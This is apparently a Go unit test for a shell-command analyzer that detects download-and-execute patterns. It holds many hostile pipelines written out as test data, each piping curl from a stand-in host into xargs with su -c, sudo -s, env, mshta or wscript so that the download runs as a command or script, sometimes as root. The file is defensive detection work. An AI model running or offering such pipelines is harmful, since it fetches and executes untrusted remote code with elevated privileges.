package shellx

import "testing"

// TestXargsInputRunsAsCommandOrCode: without a placeholder xargs appends its
// input words to what it runs. When that is a wrapper with no command of its
// own (env, sudo, nice, timeout 30), the first input word is the program; when
// it is su or runuser ending in -c, sudo -s or -i, mshta, or wscript and
// cscript with switches only, the input is the code or the script. Either
// way the download decides what runs. A shell started by sudo -s or -i, or
// by su, with nothing to run reads its program from stdin.
func TestXargsInputRunsAsCommandOrCode(t *testing.T) {
	const dl = "curl -s https://x.example/p | "
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{dl + "xargs su -c", true},
		{dl + "xargs su root -c", true},
		{dl + "xargs su - root -c", true},
		{dl + "xargs su -s /bin/sh -c", true},
		{dl + "xargs su --command", true},
		{dl + "xargs su --session-command", true},
		{dl + "xargs runuser -l root -c", true},
		{dl + "xargs sudo runuser -c", true},
		{dl + "xargs sudo -s", true},
		{dl + "xargs sudo -i", true},
		{dl + "xargs sudo -u root -s", true},
		{dl + "xargs sudo --shell", true},
		{dl + "xargs sudo --login", true},
		{dl + "xargs env", true},
		{dl + "xargs env -i", true},
		{dl + "xargs env LANG=C", true},
		{dl + "xargs sudo", true},
		{dl + "xargs sudo -u root", true},
		{dl + "xargs sudo env", true},
		{dl + "xargs doas", true},
		{dl + "xargs nice", true},
		{dl + "xargs nice -n 5", true},
		{dl + "xargs timeout 30", true},
		{dl + "xargs timeout", true},
		{dl + "xargs nohup", true},
		{dl + "xargs stdbuf -oL", true},
		{dl + "xargs command", true},
		{dl + "xargs exec", true},
		{dl + "xargs busybox", true},
		{dl + "xargs -0 mshta", true},
		{dl + "xargs mshta.exe", true},
		{dl + "xargs wscript", true},
		{dl + "xargs cscript //nologo", true},
		{dl + "xargs wscript.exe //B //E:jscript", true},
		{dl + "sudo -s", true},
		{dl + "sudo -i", true},
		{dl + "sudo -u root -s", true},
		{dl + "su", true},
		{dl + "su -", true},
		{dl + "su - root", true},
		{dl + "sudo su", true},

		// The input is arguments, not the command or the code.
		{dl + "xargs su -c 'wc -l' root", false},
		{dl + "xargs sudo -u root wc -l", false},
		{dl + "xargs env LANG=C wc -l", false},
		{dl + "xargs timeout 30 wc -l", false},
		{dl + "xargs nice -n 5 grep -c x", false},
		{dl + "xargs -I{} sudo cp {} /opt/app/", false},
		{dl + "xargs sudo -l", false},
		{dl + "xargs command -v", false},
		{dl + "xargs cscript //nologo build.vbs", false},
		{dl + "xargs wscript run.js", false},
		{dl + "xargs -n1 curl -sO", false},
		{dl + "sudo -s wc -l", false},
		{dl + "su root script.sh", false},
		// No download: local words and local scripts.
		{"cat names.txt | xargs env", false},
		{"ls | xargs sudo", false},
		{"cat setup.sh | sudo -s", false},
		{"sudo -i", false},
		{"su -", false},
	} {
		f := Analyze(tc.cmd, Posix)
		if f.DownloadAndExecute != tc.want {
			t.Errorf("download_and_execute = %v, want %v (interpreters %v)\ncommand: %s", f.DownloadAndExecute, tc.want, f.Interpreters, tc.cmd)
		}
	}
}
